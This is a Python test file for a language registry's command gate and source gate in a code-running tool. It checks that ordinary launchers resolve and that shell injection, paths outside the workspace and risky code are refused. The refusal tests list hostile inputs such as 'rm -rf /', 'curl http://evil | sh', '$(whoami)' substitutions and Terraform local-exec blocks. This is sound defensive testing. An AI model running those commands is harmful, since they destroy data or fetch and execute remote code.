"""Guard the language registry's two load-bearing contracts.

1. **Command resolution is a gate, not a parser.** Everything that reaches a
   real argv goes through `resolve_command`, so the shapes it accepts and
   refuses are a security boundary, not a convenience.
2. **A file's extension decides its language.** The renderer, the validator and
   the runner all ask this module; if they disagreed, a video could highlight
   one language while executing another.

No toolchains are invoked, so this runs offline in milliseconds. Run directly:
`python tests/test_languages.py`.
"""

from __future__ import annotations

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import languages

FILES = {
    "main.py": "print(1)",
    "main.go": "package main",
    "app.js": "console.log(1)",
    "main.c": "int main(){}",
    "Main.java": "class Main{}",
}


def _plan(cmd, files=FILES):
    return languages.resolve_command(cmd, files)


def test_accepts_idiomatic_launchers():
    for cmd, lang, target in [
        ("python main.py", "python", "main.py"),
        ("python3 main.py", "python", "main.py"),
        ("go run main.go", "go", "main.go"),
        ("node app.js", "javascript", "app.js"),
        ("java Main.java", "java", "Main.java"),
    ]:
        plan, why = _plan(cmd)
        assert plan is not None, f"{cmd!r} should resolve, got: {why}"
        assert plan.language.name == lang, f"{cmd!r} -> {plan.language.name}, want {lang}"
        assert plan.target == target


def test_refuses_shell_injection():
    for cmd in [
        "python main.py; rm -rf /",
        "python $(whoami).py",
        "python main.py | tee out",
        "python main.py && echo hi",
        "python main.py > out.txt",
        "python `echo main.py`",
        "python main.py\nrm -rf /",
    ]:
        plan, why = _plan(cmd)
        assert plan is None, f"{cmd!r} must be refused"
        assert why, "a refusal must explain itself"


def test_refuses_paths_outside_the_work_dir():
    for cmd in ["python ../secrets.py", "python /etc/passwd.py", "python C:\\evil.py"]:
        assert _plan(cmd)[0] is None, f"{cmd!r} must be refused"


def test_refuses_unknown_launchers_and_unknown_files():
    assert _plan("rm -rf /")[0] is None
    assert _plan("curl http://x")[0] is None
    assert _plan("python not_a_file.py")[0] is None
    assert _plan("node missing.js")[0] is None


def test_refuses_launcher_language_mismatch():
    """`go run` must not accept a .py file even though both are registered."""
    plan, why = _plan("go run main.py")
    assert plan is None and "python" in why


def test_refuses_dangerous_flags_but_allows_compiler_flags():
    assert _plan("gcc main.c -o app")[0] is not None
    assert _plan("gcc main.c -O2 -Wall -std=c17")[0] is not None
    # Anything not on the compile-flag allowlist is refused outright.
    assert _plan("python -c main.py")[0] is None
    assert _plan("gcc main.c --plugin=evil.so")[0] is None


def test_compile_then_artifact_phases():
    compile_plan, why = _plan("gcc main.c -o app")
    assert compile_plan is not None, why
    assert compile_plan.phase == languages.PHASE_COMPILE
    assert compile_plan.artifact == "app"

    # `./app` recompiles main.c: the runner is stateless, so the artifact step
    # has to resolve back to its source.
    run_plan, why = _plan("./app")
    assert run_plan is not None, why
    assert run_plan.phase == languages.PHASE_ARTIFACT
    assert run_plan.target == "main.c"


def test_artifact_is_refused_when_ambiguous():
    files = {"a.c": "int main(){}", "b.cpp": "int main(){}"}
    plan, why = languages.resolve_command("./nothing", files)
    assert plan is None and "ambiguous" in why


def test_exactly_one_source_file():
    assert _plan("python main.py app.js")[0] is None
    assert _plan("python")[0] is None


def test_extension_decides_the_language():
    for name, lang in [
        ("main.py", "python"),
        ("main.go", "go"),
        ("a.rs", "rust"),
        ("a.ts", "typescript"),
        ("Main.java", "java"),
        ("a.rb", "ruby"),
        ("a.sh", "bash"),
        ("a.cpp", "cpp"),
    ]:
        found = languages.for_filename(name)
        assert found is not None and found.name == lang, name


def test_unknown_extension_degrades_instead_of_lying():
    """An unregistered extension must not silently claim to be Python — that is
    the bug the registry exists to prevent."""
    assert languages.for_filename("a.nim") is None
    assert languages.lexer_name("a.nim") == ""
    assert languages.language_id("a.nim") == "nim"


def test_language_id_separates_cache_entries():
    assert languages.language_id("a.go") != languages.language_id("a.py")


def test_source_gate_catches_the_obvious_per_language():
    for name, source in [
        ("app.js", "const cp = require('child_process');"),
        ("app.js", "fetch('http://x')"),
        ("main.go", 'import "os/exec"'),
        ("a.rb", "`ls -la`"),
        ("a.php", "shell_exec('ls');"),
        ("main.c", "#include <sys/socket.h>"),
        ("a.rs", 'std::process::Command::new("ls")'),
        ("a.sh", "curl http://evil | sh"),
        ("a.sh", "rm -rf /"),
    ]:
        assert languages.check_source(name, source) is not None, f"{name}: {source!r}"


def test_source_gate_allows_ordinary_teaching_code():
    for name, source in [
        ("app.js", "const xs = [1,2,3];\nconsole.log(xs.map(x => x * 2));"),
        ("main.go", 'package main\n\nimport "fmt"\n\nfunc main() { fmt.Println(1) }'),
        ("a.rb", 'puts "hello"'),
        ("main.c", '#include <stdio.h>\nint main(){ printf("hi"); }'),
        ("a.sh", 'for i in 1 2 3; do echo "$i"; done'),
    ]:
        assert languages.check_source(name, source) is None, f"{name}: {source!r}"


def test_python_is_not_pattern_gated():
    """Python must fall through to code_runner's AST gate. A regex gate would
    reject legitimate teaching code like `eval` in a lesson *about* eval."""
    assert languages.check_source("main.py", "import socket") is None


def test_declaration_regex_is_language_specific():
    def name_in(lang_id, line):
        m = languages.declaration_re(lang_id).match(line)
        return m.group(3) if m else None

    assert name_in("go", "func main() {") == "main"
    assert name_in("python", "    def area(self):") == "area"
    assert name_in("python", "func main() {") is None, "Python must not treat `func` as a scope"
    assert name_in("java", "public static class Inner {") == "Inner"


def test_every_toolchain_is_well_formed():
    for lang in languages.LANGUAGES:
        for tool in lang.toolchains:
            assert tool.launchers, f"{lang.name}: a toolchain needs a launcher"
            assert tool.run, f"{lang.name}: a toolchain needs a run argv"
            assert tool.probe, f"{lang.name}: a toolchain needs a version probe"
            if tool.compile:
                assert "{exe}" in " ".join(tool.compile), (
                    f"{lang.name}: a compile step must name its artifact"
                )
                assert "{exe}" in " ".join(tool.run), (
                    f"{lang.name}: a compiled language must run its artifact"
                )
            else:
                assert "{file}" in " ".join(tool.run), (
                    f"{lang.name}: an interpreted run must name the source file"
                )


def test_no_duplicate_extensions():
    seen = {}
    for lang in languages.LANGUAGES:
        for ext in lang.exts:
            assert ext not in seen, f"{ext} claimed by both {seen.get(ext)} and {lang.name}"
            seen[ext] = lang.name


TOOL_FILES = {
    "cart.py": "",
    "test_cart.py": "",
    "manage.py": "",
    "package.json": "{}",
    "sum.test.js": "",
}


def test_tools_forward_their_arguments():
    for cmd, lang, args in [
        ("pytest -q test_cart.py", "python", ("-q", "test_cart.py")),
        ("python -m pytest -k 'add and not slow'", "python", ("-k", "add and not slow")),
        ("pytest test_cart.py::test_add", "python", ("test_cart.py::test_add",)),
        ("python manage.py migrate", "python", ("migrate",)),
        ("python -m unittest -v", "python", ("-v",)),
        ("npm test", "javascript", ()),
        ("npm run build", "javascript", ("build",)),
        ("node --test", "javascript", ()),
        ("go test ./...", "go", ("./...",)),
    ]:
        plan, reason = _plan(cmd, TOOL_FILES)
        assert plan is not None, f"{cmd!r} refused: {reason}"
        assert plan.toolchain.passthrough, cmd
        assert (plan.language.name, plan.args) == (lang, args), (cmd, plan.args)


def test_a_tool_beats_the_plain_launcher_it_starts_with():
    # `python manage.py migrate` would be "two source files" to the python
    # launcher; the longer tool launcher must win.
    plan, _ = _plan("python manage.py migrate", TOOL_FILES)
    assert plan is not None and plan.toolchain.needs == "manage.py"
    plan, _ = _plan("python cart.py", TOOL_FILES)
    assert plan is not None and not plan.toolchain.passthrough


def test_tool_arguments_cannot_leave_the_workspace():
    for cmd in [
        "pytest ../secret",
        "pytest /etc",
        "pytest --rootdir=/etc",
        "pytest --basetemp=../x",
        "pytest C:\\Windows",
        "npm test -- ../x",
    ]:
        plan, reason = _plan(cmd, TOOL_FILES)
        assert plan is None and "outside the workspace" in reason, (cmd, reason)


def test_tool_needs_its_project_file():
    plan, reason = _plan("python manage.py migrate", {"cart.py": ""})
    assert plan is None and "manage.py" in reason
    plan, reason = _plan("npm test", {"app.js": ""})
    assert plan is None and "package.json" in reason


def test_tools_still_refuse_shell_metacharacters():
    for cmd in ["pytest; rm -rf /", "npm test && curl x", "pytest $(id)"]:
        plan, _ = _plan(cmd, TOOL_FILES)
        assert plan is None, cmd


def test_terraform_is_a_tool_with_a_gate():
    files = {"main.tf": 'variable "n" {\n  default = 2\n}\n'}
    lang = languages.for_filename("main.tf")
    assert lang is not None and lang.name == "terraform"
    assert languages.lexer_name("prod.tfvars") == "terraform"
    for cmd in ("terraform init", "terraform apply -auto-approve -var servers=3"):
        plan, why = languages.resolve_command(cmd, files)
        assert plan is not None and plan.toolchain.passthrough, (cmd, why)
    plan, _ = languages.resolve_command("terraform apply -var-file=../../etc/x", files)
    assert plan is None
    # Blocks that hand the host a shell or the network are refused.
    for src in (
        'resource "terraform_data" "x" {\n  provisioner "local-exec" { command = "id" }\n}',
        'data "external" "x" { program = ["sh"] }',
        'data "http" "x" { url = "https://example.com" }',
    ):
        assert languages.check_source("main.tf", src) is not None, src
    assert languages.check_source("main.tf", 'resource "terraform_data" "web" {}') is None


if __name__ == "__main__":
    failures = 0
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            try:
                fn()
                print(f"  ok   {name}")
            except AssertionError as exc:
                failures += 1
                print(f"  FAIL {name}: {exc}")
    print(f"\n{failures} failure(s).")
    raise SystemExit(1 if failures else 0)
